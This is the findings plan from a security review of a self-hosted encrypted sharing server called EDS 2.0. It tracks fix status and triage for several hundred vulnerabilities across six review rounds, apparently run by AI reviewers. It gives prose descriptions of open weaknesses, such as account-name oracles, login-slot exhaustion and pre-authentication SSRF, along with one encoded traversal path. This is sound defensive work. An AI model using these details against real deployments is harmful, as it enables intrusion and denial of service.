# EDS 2.0: findings plan

Date: 2026-12-03. The statuses refer to `feature/refactor` at **19993be2** (the topics 1 to 10, the round 2 and 3 work, the fixes of 5061745d and 9d6f051d and the load-test and Definition-of-done work of 2026-12-03; the commits after 9d6f051d only change documents); scope and relevance were classified on 2026-12-02, and for the rows of round 5, the `DOC5` rows and the rows of round 6 on 2026-12-03 (the coordinator's proposal; the owner may overrule).

Verification of the code (verified code 9d6f051d; cffe3959 and 19993be2, the head of these statuses, only change documents): green. eds-api 374 tests; eds-core 1967 tests (3 skipped); eds-quarkus 116 (3 skipped); the harness runs 30; EdsStoneTest 3; SonarQube quality gate OK with 95.9 % coverage of the new code. A 30 minute load test on cffe3959: 14,221,035 requests, 0 failed, 0 ERROR lines, 0 deadlocks. **Not part of this verification:** the 4 hour load test (`ITERATIONS.md`, section 7). A review of the whole backend ran on cffe3959 (round 6, below; read-only, nothing was run); Rune and Tolk were not reviewed in it, the last review which covered them is round 4 (572d3580).

This plan is temporary (`ITERATIONS.md`, `PLAN.md` Definition of done, rule 5): a finding which is fixed keeps one row in the Overview with the commit(s) of its fix and nothing else; its details are in the commit messages and the history of this file. At the end the plan holds only the issues which are still open and accepted as non-blocking for 2.0.

## Method

Six review rounds of the whole code base: rounds 1 to 4 each with seven independent reviewers (authorization, cryptography, HTTP and availability, data and peers, Rune, Tolk and operations, a black-box attacker), rounds 5 and 6 with six and the backend only; each finding proved on a throwaway stone (H2, PostgreSQL with two stones where it matters) or marked SUSPECTED (all of round 6). The reproductions stayed on the computer which ran the review (they are not in git); the details below keep the steps to reproduce in a line or two.

- **Round 1** (2026-11-30, the tree of that day): 83 report findings merged into 67, and DATA-6 and DATA-7 found while fixing, 69 in all, with the ids AUTH, ACCESS, CRYPTO, AVAIL, INPUT, DATA, PEER, WEB, CLI, OPS (the mapping to the report ids is in the history of this file, bc13ac3b).
- **Round 2** (2026-12-02, 6ba8107d, after the night's improvement streams): 61 findings. Their report ids collide with round 1, so they are written `R2-AUTHZ-1`, `R2-CRYPTO-1`, ... here. Fixed by streams A1, A2, B1, B2, C, D.
- **Round 3** (7d49c1ec, after the round-2 fixes): 39 findings, ids `AUTHZ3-n`, `CRYPTO3-n`, `HTTP3-n`, `DATA3-n`, `RUNE3-n`, `OPS3-n`, `BLACKBOX3-n`. Fixed by streams R3-1 (names, seals, passphrase floor), R3-2 (locks, races), R3-3 (HTTP), R3-4 (MasterKey), R3-5 (Rune, Tolk, operations).
- **Round 4** (572d3580, after the round-3 fixes): 58 findings, ids `AUTHZ4-n` ... `BLACKBOX4-n`. Fixed by streams F1 to F4 on `iteration/round-2`, which is **not merged** (see "Parked work"); only six single topics reached `feature/refactor` since (move under a folder, curl without a proxy for secrets, Sessions sealed with the old MasterKey behind the take-over, a flaky assertion of MasterKeyRotationIT, the body limits of the proxy templates, one next MasterKey for every stone).
- **Topic reviews** (narrow reviews of topics 1, 2, 3, 5 and 6): 23 findings with the reviews' own ids (`TOPIC1-n`, `T2-n`, `T3-n`, `T5-n`, `TOPIC6-n`; topic 4 had no review), and eight findings of this phase without a report id, `NEW-1` to `NEW-10` (NEW-4 is T2-1 and NEW-9 is TOPIC6-6, so they have no row of their own).
- **Round 5** (2026-12-03, bddf7ff6, six reviewers: authorization, cryptography, HTTP and availability, data, features, black-box and operations; read-only, fresh, backend only): 60 findings, ids `R5-AUTHZ-n`, `R5-CRYPTO-n`, `R5-HTTP-n`, `R5-DATA-n`, `R5-FEAT-n`, `R5-BBOX-n` (their report ids collide with round 1 and 2). Merged below ("Round 5"); none of it is fixed yet.
- **Round 6** (2026-12-03, cffe3959, six reviewers, whole backend, READ-ONLY because a load test ran: all findings are suspected, nothing was reproduced): 88 reported = 50 duplicates + 38 new + 0 not real; triage by three matchers, regression check against the round-1 tree bc13ac3b^: 15 of the 38 new are regressions of our own earlier changes, 23 independent; ids `R6-AUTHZ-n`, `R6-CRYPTO-n`, `R6-HTTP-n`, `R6-DATA-n`, `R6-FEAT-n`, `R6-BBOX-n` (the report ids collide with earlier rounds). Merged below ("Round 6"). **This is the last intake of new findings (owner, 2026-12-03): findings are solved one by one under DOD-LEVELS.md; later reviews report misses of our changes only.**
- The reviews of the parked streams (`F1-n` to `F4-n`) concern code which exists only on `iteration/round-2`; they are listed under "Parked work", not as rows.

Every later round attacked the fixes of the earlier ones again (other endpoint, encoding, race, role, restart, the other stone). The status of a row follows these rules:

- **Fixed (commits)**: the fix is in `feature/refactor` and no later round found it broken or partly held. When a later round found a remaining variant and that variant was fixed too, the row names all the commits.
- **Partly (commits); rest: id**: fixed in part; the rest is the finding named (its own row), or is written in the details ("see details").
- **Open**: not fixed in `feature/refactor`. "(parked fix)" says that a fix was built and reviewed on `iteration/round-2`; the details name its commits.
- **By design / Accepted**: where an owner decision, a plan or the report says so.
- **Accepted (small groups: reason)**: classified on 2026-12-02 by the small-group lens (see "Relevance for 2.0" in the Summary): the finding needs a hostile Member, a sustained attacker, or concerns only tooling or operations. The owner may overrule it. A parked fix of such a row is not needed for 2.0.
- **Scope** and **Relevance** columns: see "Relevance for 2.0" in the Summary; Fixed rows have the relevance `-`. Rows classified `Blocks` are listed first in the Overview and in the Details.
- The same flaw found by several reviewers is one row with all its ids (40 such rows, 49 ids folded in).

Not covered by any round: the click flow with real end-to-end chambers in Firefox and Safari and the installed PWA, WebRTC calls, Windows and macOS behaviour of Tolk, HTTP/2 attacks beyond bodies (rapid reset, CONTINUATION, HPACK), request smuggling behind a real proxy, the real container image under SELinux, backup and restore with a newer MasterKey version, the major upgrade path, 2^31 identity exhaustion, loads longer than the load test.

### Round 5

Reviewers' reports: `.claude/scratch/review/round5/` (`authz.md`, `crypto.md`, `http.md`, `data.md`, `features.md`, `blackbox.md`; the PoCs are in the folder of each area, not in git). The reviewers did not know this file, so every finding was matched here by reading both texts and the code.

- **Counts:** 60 reported. **21 are duplicates of existing rows** (18 rows, their ids added to the ID cell and a line "Re-found in round 5" in their details). **39 are new findings**, written as **41 new rows**: 35 rows for 38 findings (three pairs of findings of one flaw are one row each: `R5-HTTP-3` / `R5-BBOX-1`, `R5-DATA-3` / `R5-DATA-4`, `R5-HTTP-7` / `R5-FEAT-7`), and 6 rows (`DOC5-1` to `DOC5-6`) for the 12 small items found by the rewrite of the documents, with `R5-AUTHZ-9` folded into `DOC5-2`. **6 are misses** of recent work (below).
- **Fixed rows moved to Partly:** `R2-HTTP-1` (the stone-wide stop by slow uploads still happens through the lock waits of requests which wait for the upload's rows, `R5-DATA-3`) and `R2-HTTP-5` (a non-normalised path such as `/api/v1/%2e%2e/x` still gets no API headers, `R5-HTTP-7`).
- **New Blocks (the coordinator's proposal):** `R5-AUTHZ-1` (an account an administrator makes keeps its key pair after the Member's own passphrase: breaks the promise on the common path).
- **Misses** (the rule: an improvement must not create findings; the reviewer named the cause, the line says what the row is):
  - `R5-HTTP-1`: miss of ef28b7c4 with 55baa707 (the new default of no trusted proxy, the delay by name and source); known trade-off, carried by AVAIL-2 and HTTP4-2 since round 4; the default makes it the normal case behind a proxy.
  - `R5-HTTP-9`: miss of 974b6000, 3e24b752 (the pace floor for uploads and downloads); new row; the effect on slow links was an owner question, the missing hint in the message was not seen.
  - `R5-CRYPTO-6`: miss of 4886af52 (the lock on a stored value of a newer MasterKey version); new row, Accept: the lock is the designed answer, the database writer who triggers it was not named.
  - `R5-CRYPTO-7`: miss of the MasterKey replacement work (flip and retire); already known as NEW-6 (Accepted).
  - `R5-BBOX-8`: miss of the feature code (the name rule of c03b7113 runs after String.trim()); new row, Info.
  - `R5-BBOX-12`: miss of the claim-code work; already known as OPS4-9 (Open).
- **Named by a reviewer as recent but not counted:** `R5-HTTP-5` and `R5-HTTP-7` (the answers and logs of 996f91e0, 4afcf2c6, 974b6000 are already carried by HTTP4-5 and HTTP4-7 with their causes), `R5-DATA-6` and `R5-DATA-3` (the lock-order work of d106c886 left the copy path and never had a lock timeout: incomplete earlier fixes, long-standing otherwise).

### Round 6

Reviewers' reports, triage and regression files: `.claude/scratch/review/round6/` (`authz.md`, `crypto.md`, `http.md`, `data.md`, `features.md`, `blackbox.md`; `match-*.md`; `regress-*.md`). The reviewers did not know this file; three matchers read both texts and the code at HEAD, and where the triage and the reviewer disagree the triage is followed. No PoC could be run (a load test ran at the time), so every finding is SUSPECTED and each Reproduction line says what would confirm it.

- **Counts:** 88 reported (AUTHZ 15, CRYPTO 17, HTTP 15, DATA 13, FEATURES 11, BLACKBOX 17). **50 are duplicates of existing rows** (49 ids added to the ID cells of existing rows with a line "Re-found in round 6" in their details; R6-CRYPTO-7, DNS rebinding of a MasterKey source, has no row and is only added to its entry in "Known limits"). **0 are not real** (one sub-claim of FEATURES-5 is, noted in R6-FEAT-5). **38 are new**, 38 new rows (`R6-AUTHZ-6, 7, 11, 13`; `R6-CRYPTO-2, 5, 9, 10, 12`; `R6-HTTP-5, 7, 8, 10, 11, 12, 14, 15`; `R6-DATA-4, 7, 8, 9, 10, 12, 13`; `R6-FEAT-3, 5, 7, 8, 10, 11`; `R6-BBOX-4, 5, 6, 9, 10, 11, 14, 17`); the sub-parts BLACKBOX-3b and FEATURES-9b are "Also" lines of `R2-HTTP-7` and `R5-FEAT-2`. None is classified Blocks. No new finding is a miss of a commit after bddf7ff6: the commits since (5061745d, 9d6f051d, harness and documents) touch none of the code behind them.
- **Regressions of our own earlier changes** (the owner's rule: a fault in code a change did not touch is a regression if the change altered what it relies on; the check compared the code at bc13ac3b^ and at HEAD): **15 of the 38**: `R6-AUTHZ-11` (f9ed7aa8), `R6-CRYPTO-2` (17d1e24e, 6a6373b8), `R6-CRYPTO-5` (b6fbd159, f9ed7aa8; documentation only), `R6-CRYPTO-10` (17d1e24e, 6a6373b8), `R6-HTTP-5` (95e790fe), `R6-HTTP-7` (996f91e0; the request side only, no larger than before), `R6-HTTP-11` (703ce1c1, 996f91e0), `R6-HTTP-12` (af5dd6fd), `R6-DATA-7` (d05fd899, b6fbd159), `R6-DATA-10` (00ae132a; the cost of the intended design), `R6-BBOX-5` (9d98cab1), `R6-BBOX-6` (703ce1c1), `R6-BBOX-9` (960f410c; documentation), `R6-BBOX-10` (703ce1c1; the documentation part), `R6-BBOX-14` (04298471; net effect better than before). Weak ones, which the owner decides whether they count: CRYPTO-5 and BBOX-10 (documentation only), HTTP-7 (no larger than before), DATA-10 (a cost of the intended design), BBOX-14 (better than before). The other 23 are long-standing. The regression rows carry "Open (regression of ...)" in their status, and a line "Regression of ..." in their details; the regression rows which the lens classifies Accept (HTTP-7, HTTP-11, DATA-10, BBOX-5, BBOX-6, BBOX-10) are Accept because of the lens, not because they are not ours: under "improvements must not create findings" the owner may want them fixed anyway.
- **Owner ruling (2026-12-03):** `R6-BBOX-5` and `R6-BBOX-6`, regressions of ours which the first proposal classified Accept, are Fix if cheap (a regression is fixed at once; the other regressions keep the proposed class until the owner rules).
- **Extensions of existing rows** (written into their "Re-found in round 6" lines): `R5-AUTHZ-1` (its proposed fix does not close variant (a), the active take-over by the administrator who makes the first choice himself; the reviewer's fix, refuse a Trustee for an account with `mustChangePassphrase`, does), `R5-DATA-7` (four facets), `AUTH-6` (a permanent Trustee), `R5-CRYPTO-3` (`eds_masterkey.kdf_iterations`), `R2-HTTP-7` (the MasterKey source is read once, `R6-BBOX-3b`), `R5-FEAT-2` (`R6-FEAT-9b`). Where the reviewer rated Medium and the triage lower (AUTHZ-2, AUTHZ-3), the row keeps its rating.

## Summary

Computed from the Overview rows by a script (one row per underlying flaw) and checked by a second count of the rows.

| Severity | Open | Partly | Fixed | By design/Accepted | Total |
|---|---|---|---|---|---|
| Critical | 0 | 0 | 0 | 0 | 0 |
| High | 2 | 2 | 4 | 0 | 8 |
| Medium | 19 | 15 | 27 | 5 | 66 |
| Low | 56 | 17 | 58 | 25 | 156 |
| Info | 38 | 8 | 28 | 18 | 92 |
| **Total** | 115 | 42 | 117 | 48 | 322 |

### Relevance for 2.0 (classification of 2026-12-02; the rows of round 5, DOC5 and round 6 of 2026-12-03)

The lens: EDS is for small groups (families, friends, associations, small businesses, usually fewer than 50 people who know each other), and its promise is that whoever administrates the server sees only ciphertext. The current focus is closing the backend (the stone: eds-api, eds-core, eds-quarkus). A finding **Blocks** 2.0 when it lets the server admin, a database reader or an outsider read plaintext, alter protected data undetected, or take over an account or the stone; when it loses data or makes data permanently unreadable in normal use (rare races included); or when it is an unsafe default of the stone for a group with no operations person. What needs a hostile Member among known people, a sustained internet attacker (temporary denial of service, no data loss), or concerns only tooling or developers, does not block: **Accept** (reason in one line), **Fix if cheap** (a small self-contained fix exists, named in the details) or **Owner decision** (a pure policy question). Rows accepted because they need a hostile Member, a sustained attacker, or are tooling-only or purely operational have the status `Accepted (small groups: ...)`; the owner may overrule any class. Rows which are partly fixed keep `Partly`, and their details say what is left.

Scope (`Backend`, `Rune`, `Tolk`, `Ops`, `Docs`) is the main place of the change; a row which touches a second scope names it in its details. Rows which are not Fixed, by scope and relevance:

| Scope | Blocks | Fix if cheap | Owner decision | Accept | Total |
|---|---|---|---|---|---|
| Backend | 1 | 91 | 19 | 31 | 142 |
| Rune | 1 | 7 | 1 | 7 | 16 |
| Tolk | 0 | 1 | 3 | 3 | 7 |
| Ops | 0 | 2 | 1 | 25 | 28 |
| Docs | 0 | 11 | 1 | 0 | 12 |
| **Total** | 2 | 112 | 25 | 66 | 205 |

### Backend blockers

One, proposed in round 5: **R5-AUTHZ-1** (an account an administrator makes keeps its key pair when the Member chooses their own passphrase, so the operator who chose the first passphrase keeps the keys; the fix is small and needs no schema change; the owner may overrule). The blocker before it (DATA-6) is fixed. The rest of the backend is 'fix if cheap' and 'owner decision' (below).

Not in the backend but classified Blocks: one Rune row (see "Parked" below), because it breaks the promise in a chamber.

### Backend: proposed topic "Simple source-independent limits on slow bodies and downloads"

The slow-body, stream-place and anonymous-flood cluster (AVAIL-1, AVAIL-2, AVAIL-3, R2-HTTP-2, R2-HTTP-6, HTTP3-2, HTTP4-1, HTTP4-2 / NEW-8, HTTP4-4 / BLACKBOX4-1, DATA4-2, T5-1) is classified **Fix if cheap, not Blocks**: each is a temporary denial of service by an outside attacker or a hostile Member while the attack runs, with no data loss and no plaintext. The owner may overrule this and make them blockers. The proposed closing topic contains only:

- per-stone caps with deadlines: a whole-body deadline for every request body (pace measured from the last byte, size classes: small JSON bodies with a short deadline, large bodies 60 s), one stone-wide heap budget, a per-download total deadline and the 32 KiB/s pace floor, one stone-wide cap of pre-AUTH sockets with the 5 s AUTH deadline;
- no per-source counting and no revocation machinery: when a cap is full the request is answered 503 and the deadlines free the places;
- the reviewed parts of the parked F1 design which fit this (78d4315d, fa65b8d9: size classes, pace from the last byte, the EDS answers 408/411/413/503 in the contract, client aborts logged without an ERROR);
- the limit written down: a flood still gives 503 to others while it runs.
- (added by round 5) a lock timeout for the transactions of the requests and a stream place for streamed copy and move, so waits for a slow upload's rows can't hold the pool of connections: R5-DATA-3 / R5-DATA-4 (and the rest of R2-HTTP-1).

### Backend: fix if cheap

- With the topic above: AVAIL-1, AVAIL-2, AVAIL-3, R2-HTTP-2, R2-HTTP-6, HTTP3-2, HTTP4-1, HTTP4-2 / NEW-8, HTTP4-4 / BLACKBOX4-1, DATA4-2, T5-1, R2-HTTP-1 (rest), R5-DATA-3 / R5-DATA-4.
- Small self-contained fixes (each named in its details): DATA-5, AUTH-3, CRYPTO-1, CRYPTO-3, CRYPTO-6, INPUT-3, INPUT-6, INPUT-12, PEER-2, R2-AUTHZ-7, R2-DATA-12, AUTHZ3-2 / BLACKBOX3-2, HTTP3-4, DATA3-1, BLACKBOX3-5, AUTHZ4-3, AUTHZ4-4, AUTHZ4-5 / BLACKBOX4-2, AUTHZ4-7, CRYPTO4-3, HTTP4-5, HTTP4-6 / DATA4-5 / BLACKBOX4-5, HTTP4-7 / BLACKBOX4-10, DATA4-1, DATA4-6, BLACKBOX4-4, BLACKBOX4-6, BLACKBOX4-12, TOPIC1-1, TOPIC1-2, NEW-2, NEW-7.
- Added in round 5 (2026-12-03): R2-HTTP-5 (rest, with R5-HTTP-7), R5-AUTHZ-4, R5-AUTHZ-6, R5-AUTHZ-7, R5-CRYPTO-2, R5-CRYPTO-3, R5-CRYPTO-9, R5-HTTP-2, R5-HTTP-3 / R5-BBOX-1, R5-HTTP-4, R5-HTTP-6, R5-HTTP-7 / R5-FEAT-7, R5-HTTP-8, R5-DATA-2, R5-DATA-5, R5-DATA-6, R5-DATA-7, R5-FEAT-1, R5-FEAT-2, R5-FEAT-3, R5-FEAT-5, R5-FEAT-8, R5-BBOX-8, R5-BBOX-10, DOC5-1, DOC5-2 / R5-AUTHZ-9, DOC5-3, DOC5-5, DOC5-6.

- Added in round 6 (2026-12-03; the Backend rows; the Docs rows are under Parked): R6-AUTHZ-6, R6-AUTHZ-7, R6-AUTHZ-11, R6-AUTHZ-13, R6-CRYPTO-2, R6-CRYPTO-10, R6-CRYPTO-12, R6-HTTP-5, R6-HTTP-8, R6-HTTP-10, R6-HTTP-12, R6-DATA-4, R6-DATA-7, R6-DATA-9, R6-FEAT-5, R6-BBOX-14; and the Fix-if-cheap items which are extensions of existing rows (R5-AUTHZ-1: refuse a Trustee for an account with `mustChangePassphrase`; R2-HTTP-7: retry the MasterKey source; R5-CRYPTO-3: clamp `eds_masterkey.kdf_iterations`; R5-DATA-7: the facets).

### Backend: owner decisions

TOPIC8-1 (seal the eds_metadata rows: a schema change, decide before go-live), AUTH-2, AUTH-4, AUTH-7 / AUTH-9 / BLACKBOX4-8, ACCESS-1, CRYPTO-7, INPUT-1, INPUT-4, INPUT-7, INPUT-10 / R2-HTTP-9, R2-HTTP-7, AUTHZ4-10, BLACKBOX4-7 (each question and the behaviour now are in the row's details; most are also in "Owner decisions waiting").

Added in round 5: R5-CRYPTO-1 (freshness of the row seals: a schema change, decide before go-live; recommendation: accept and document), R5-CRYPTO-4 (floor of the PBKDF2 iterations; recommendation 100000), R5-HTTP-9 (default pace floor for slow links), R5-FEAT-4 (removal of a departed Member's entries).

Added in round 6: R6-FEAT-3, R6-FEAT-7 (FEAT-3: whether the parent's remove rule covers its descendants; FEAT-7: a new position for an edit and a close, or the relist rule).

### Parked: Rune, Tolk, Ops, Docs (not the current focus)

The rows stay in the Overview; counts only here.

- Rune: 16 rows (1 Blocks, 7 Fix if cheap, 1 Owner decision, 7 Accept).
- Tolk: 7 rows (1 Fix if cheap, 3 Owner decision, 3 Accept).
- Ops: 28 rows (2 Fix if cheap, 1 Owner decision, 25 Accept).
- Docs: 12 rows (11 Fix if cheap, 1 Owner decision).
- The Rune row classified Blocks is RUNE4-2 (positions in a chamber cross the stone in clear).

## Overview

| ID | Severity | Status | Scope | Relevance | Title | Where |
|---|---|---|---|---|---|---|
| DATA-3 | Low | Fixed (f9ed7aa8, 1a6f9dea, 505c7823, 4886af52, 1f798093, 4b37a23d) | Backend | - | Roles, trust levels and settings are not authenticated in the database: a user with write access promotes themselves without any key | eds-schema.sql (eds_trustees.trust_level, eds_members.member_role, eds_settings), row seals (RowSeal) |
| DATA-6 | Low | Fixed (a9ef37bb, 643dc93e) | Backend | - | Data encrypted just as a rotation starts: the Trustee is unwrapped before the Circle lock, so content may be sealed under a secret being replaced | managers/MediaManager.java, ProcessDataManager.java, UploadDataManager.java |
| AUTHZ4-1 | Medium | Fixed (7e627324, e437304a) | Backend | - | A Trustee row added while the Member rotates their keys is wrapped to the old keys: the Circle stays unreadable and every later key rotation fails | eds-core/.../managers/ProcessTrusteeManager.java:100-124; ProcessMemberManager.java:718-751 rekeyMember |
| CRYPTO4-1 | Low | Fixed (4b37a23d) | Backend | - | Circle names (and Data Object names) are not sealed: a database writer swaps two Circle names and a Member posts private content into the other Circle | eds-core/.../model/entities/CircleEntity.java:150-154; MetadataEntity (no seal) |
| RUNE4-2 | Medium | Open (parked fix) | Rune | Blocks | In a chamber, the "passed on and not kept" positions cross the stone as plain JSON, and Rune doesn't say so | webui/src/features/reporter.ts:76-82; components/location-pane.ts:84-94, 167 |
| R5-AUTHZ-1 / R6-AUTHZ-1 | Medium | Open | Backend | Blocks | An account an administrator makes keeps its key pair when the Member chooses their own passphrase: the administrator who knew the first passphrase keeps the keys | ProcessMemberManager.updateMember (first choice) -> AbstractManager.changePassphrase (keeps keyPair, :859); createMember -> newAccount (:737) |
| AVAIL-1 | High | Partly (95e790fe, 974b6000, 3e24b752, 996f91e0); rest: HTTP4-4 | Backend | Fix if cheap | Any Member can starve the whole stone with slow-reading downloads (DB pool and workers held by streaming) | GET /api/v1/data/{id}/content: eds-core/.../services/DataService.java, stream/ContentStreamer, StreamLimit |
| AVAIL-2 / R5-HTTP-1 | Medium | Partly (29a3af17, ef28b7c4); rest: AUTHZ4-4; one source behind an untrusted proxy (owner decision) | Backend | Fix if cheap | Anonymous flood of wrong-passphrase logins exhausts the PBKDF2 places: legitimate logins fail with 503 (SERVICE_BUSY) | eds-core/.../jce/PassphraseLimit.java, AbstractManager.verifyRequest/unknownAccount, POST /members/login |
| AVAIL-3 | Medium | Partly (29a3af17, 5c45a011); rest: R2-HTTP-6 | Backend | Fix if cheap | Pre-authentication WebSocket slots (256 global) can be held by anonymous clients, refusing real users | eds-core/.../socket/SocketHub.java (MAX_WAITING_FOR_AUTH, PreAuthSlots), SocketEndpoint.java |
| AVAIL-4 / R6-HTTP-9 | Low | Partly (703ce1c1, 996f91e0); rest: BLACKBOX4-9 | Backend | Accept | No read/idle timeout and no connection cap: slow-request (slowloris) connections stay open indefinitely | eds-quarkus/src/main/resources/application.properties (idle/read timeouts; no connection cap, no header deadline) |
| AVAIL-5 | Low | Fixed (703ce1c1) | Backend | - | Unauthenticated requests may carry a credential of up to the body limit (about 16 MiB) | eds-api/.../requests/Authentication.java:validate, ProcessMemberRequest |
| AVAIL-6 | Low | Fixed (703ce1c1) | Backend | - | No limit on the number of entries in `secrets` (10,000 accepted, duplicates accepted) | eds-core/.../managers/ProcessTrusteeManager.java (PUT /circles/{id}/secrets), ProcessTrusteeRequest |
| DATA-1 | High | Fixed (4b9cc97a) | Backend | - | A stale CircleEntity is written back after the row lock: a rotation racing a rename, a rotate request or a Trustee removal destroys the Circle's external key | ProcessCircleManager.updateCircle/rotateCircle, ProcessTrusteeManager.removeTrustee, CommonDao.lockCircle |
| DATA-2 | Low | Fixed (b4007a18, 00ae132a) | Backend | - | A Circle can be left without any Administrator (the last Administrator may remove or demote themselves) | ProcessTrusteeManager.removeTrustee/alterTrustee, ProcessMemberManager delete/invalidate |
| DATA-4 | Low | Fixed (b4007a18, 4afcf2c6, 5061745d) | Backend | - | Concurrent change of one object ends in a 500 (deadlock, stale row or foreign key violation) instead of a clean refusal | ProcessDataManager.moveData, CommonDao.refusal, UploadDataManager |
| DATA-5 / R6-DATA-11 | Info | Open | Backend | Fix if cheap | Integer identities (eds_sessions.id and all others) are 32 bit | eds-core/src/main/resources/META-INF/eds-schema.sql (INTEGER GENERATED BY DEFAULT AS IDENTITY) |
| DATA-7 | Low | Fixed (0ad136d8) | Backend | - | A download prepared just before a rotation of the Circle Secret ends answers 500 with an error id instead of succeeding | stream/ContentStreamer.java, services/DataService.java (content, streamOf) |
| AUTH-1 | Medium | Fixed (703ce1c1, 55baa707, 73c6fde5) | Backend | - | Brute-force lock is off by default (eds.auth.max.failed.attempts = 0) | eds-core/.../enums/StandardSetting.java (eds.auth.delay.*), managers/LoginDelay.java |
| AUTH-2 | Medium | Open (parked fix) | Backend | Owner decision | With the lock enabled, anyone can lock out any account, including the System Administrator | eds-core/.../model/CommonDao.java:beginAttempt, managers/AuthAttempts.java |
| AUTH-3 / R5-AUTHZ-2 / R6-AUTHZ-4 | Medium | Open | Backend | Fix if cheap | Unauthenticated oracle for account names, pending invitations and Circle membership (a request with a circleId answers before the passphrase is checked) | eds-core/.../managers/AuthAttempts.java:findAccount, CommonDao.findMemberByNameAndCircleId |
| AUTH-4 / R6-AUTHZ-9 | Medium | Open | Backend | Owner decision | A Session alone suffices for operations which create durable access or destroy data (createMember ADMIN, invite, alterMember, settings, Circle delete, rotation) | ProcessMemberManager.requirePassphraseFor, ProcessCircleManager.deleteCircle, SettingManager |
| AUTH-5 | Medium | Fixed (b4007a18) | Backend | - | An invitation can be accepted by many parallel requests; the last writer wins the account | ProcessMemberManager.processInvitation |
| AUTH-6 / R6-AUTHZ-2 | Medium | Accepted (small groups: hostile demoted Circle Administrator needed; invitations expire) | Backend | Accept | A pending invitation outlives the rights of the one who issued it | ProcessMemberManager.inviteMember / processInvitation, InvitationEntity |
| AUTH-7 / AUTH-9 / BLACKBOX4-8 / R5-AUTHZ-3 | Medium | Open (parked fix) | Backend | Owner decision | Any Member can mint accounts without the System Administrator (open registration), including accepting their own invitation | ProcessMemberManager.inviteMember, ProcessCircleManager.perform, processInvitation |
| AUTH-8 | Medium | Partly (b4007a18); rest: see details | Backend | Accept | Dummy PBKDF2 for an unknown name uses the current iteration setting, not the account's: timing oracle for names after a change of eds.crypto.pbe.iterations | AbstractManager.spendThePassphraseCost, CommonDao.findMemberOfHighestPasswordCost |
| ACCESS-1 / R6-AUTHZ-15 | Medium | Open | Backend | Owner decision | Any ADMIN-role account (not only the first) can delete any Circle and any Member and change all settings; the Circle delete rule contradicts its Javadoc | ProcessCircleManager.hasAdminRights/deleteCircle, SettingManager, deleteMember |
| ACCESS-2 | Medium | Accepted (small groups: hostile Circle Administrator needed; the Member can leave) | Backend | Accept | A Circle administrator can force any existing Member into a Circle without consent and chooses that Member's Circle secret | ProcessMemberManager.inviteMember -> addToCircle |
| ACCESS-3 / R5-AUTHZ-8 | Low | Accepted (small groups: Members know each other; only Members see the list) | Backend | Accept | Every Member sees every account, including pending invitations, the first administrator and who must still change the passphrase | eds-core/.../managers/FetchMemberManager.java:perform (list branch) |
| ACCESS-4 | Low | Fixed (04298471, 1d088f34, 69da6e0b) | Backend | - | A fresh stone is claimed by the first request that carries credentials, and that account becomes the System Administrator | AbstractManager.claimStone, MasterKeyManager.checkPermitted |
| ACCESS-5 | Low | Fixed (b4007a18) | Backend | - | A Member can inject "files changed" notifications into any Circle whose id he knows | eds-core/.../ShareBean.java circlesOf / processData |
| CRYPTO-1 | Medium | Partly (1ef326e3, 443e12de); rest: AUTHZ4-5 | Backend | Fix if cheap | The "128 bit" entropy estimator accepts natural-language and keyboard-pattern passphrases (and MasterKey secrets) of 20-45 bits | eds-core/.../jce/EntropyVerifier.java (passphrase floor), Tolk's port |
| CRYPTO-2 / R6-BBOX-16 | Medium | Partly (04298471, 5e5a8106, 6a6373b8, 69da6e0b); rest: BLACKBOX4-3 | Backend | Accept | POST /masterKey reads its source URL before any passphrase check while the stone is locked or unclaimed: blind SSRF, timing oracle, block of the unlock path | MasterKeyManager.perform/readSecretWhileLocked/checkPermitted, jce/MasterKey source readers |
| CRYPTO-3 | Medium | Partly (17d1e24e); rest: AUTHZ4-5 | Backend | Fix if cheap | The MasterKey is not stretched and its key check value sits in the database: offline guess oracle for a weak MasterKey source | eds-core/.../jce/MasterKey.java (derive, stretch, kcv), MasterKeyManager setup |
| CRYPTO-4 | Low | Fixed (1a6f9dea, 505c7823) | Backend | - | The sealed author of a feature entry is not bound to the entry | managers/EntrySeals.java sealAuthor/tryOpenAuthor |
| CRYPTO-5 | Low | Fixed (b6fbd159, 17d1e24e, 4886af52, 69da6e0b) | Backend | - | One MasterKey wrap key with random 96-bit nonces for everything, and no way to rotate the MasterKey | jce/Crypto.sealWithMasterKey, jce/MasterKey, MasterKeyManager/MasterKeyRotation* |
| CRYPTO-6 / R5-CRYPTO-5 / R5-CRYPTO-10 / R6-CRYPTO-11 | Info | Partly (69da6e0b); rest: see details | Backend | Fix if cheap | Secrets are not wiped from the heap | jce/Crypto.java derivePasswordKey (PBEKeySpec), jce/MasterKey, RotationBean |
| CRYPTO-7 / R5-BBOX-3 / R6-CRYPTO-8 / R6-CRYPTO-15 | Info | Open | Backend | Owner decision | Key derivation details deviate from common practice | jce/Crypto.generateSecretChars, KeyAlgorithm.PBE_GCM_256, MasterKey.peersKey, StatusManager.checksum |
| CRYPTO-8 / R5-CRYPTO-8 | Info | By design | Backend | Accept | What the database shows without the MasterKey: names and exact sizes in clear | eds-core/src/main/resources/META-INF/eds-schema.sql (eds_metadata.name, sizes) |
| CRYPTO-9 / R6-BBOX-8 | Info | Partly (69da6e0b); rest: see details | Backend | Accept | Download token is a bearer secret in the URL query, valid 60 minutes by default | managers/MediaManager.java downloadToken/openDownloadToken, services/DataService (content?token) |
| INPUT-1 / R5-BBOX-4 | Medium | Partly (b4007a18, 1d4bc290, c03b7113); rest: AUTHZ4-7, AUTHZ4-3, BLACKBOX4-6 | Backend | Owner decision | Names are not validated or normalised (look-alikes, zero-width, bidi, NBSP, NUL, empty); Circle, object and entry names accept control and bidi characters | eds-api/.../requests/AbstractRequest.java name checks, CaseFolding, ProcessMemberManager |
| INPUT-2 | Low | Fixed (703ce1c1) | Backend | - | Settings are not validated: session and invitation values break every login or make Sessions endless; PBKDF2 iterations may be 1000 to 999,999,999 | managers/SettingManager.java checkAllowedValues |
| INPUT-3 | Low | Partly (703ce1c1, 6a6373b8, 4afcf2c6); rest: HTTP4-7 | Backend | Fix if cheap | Unhandled errors return raw exception text (SQL statement, NullPointerException message); a null pageSize gives a 500 | services/CommonService.java runRequest, FailureMapper |
| INPUT-4 / R6-AUTHZ-8 | Low | Open | Backend | Owner decision | Circle names are an existence oracle across the stone | eds-core/.../managers/ProcessCircleManager.java (name conflict on create and rename) |
| INPUT-5 | Low | Fixed (703ce1c1, ef6b0461) | Backend | - | API (JSON) responses carry no Cache-Control or X-Content-Type-Options; only the PWA paths and the content endpoint get security headers | ApiHeaders filter, eds-quarkus/src/main/resources/application.properties |
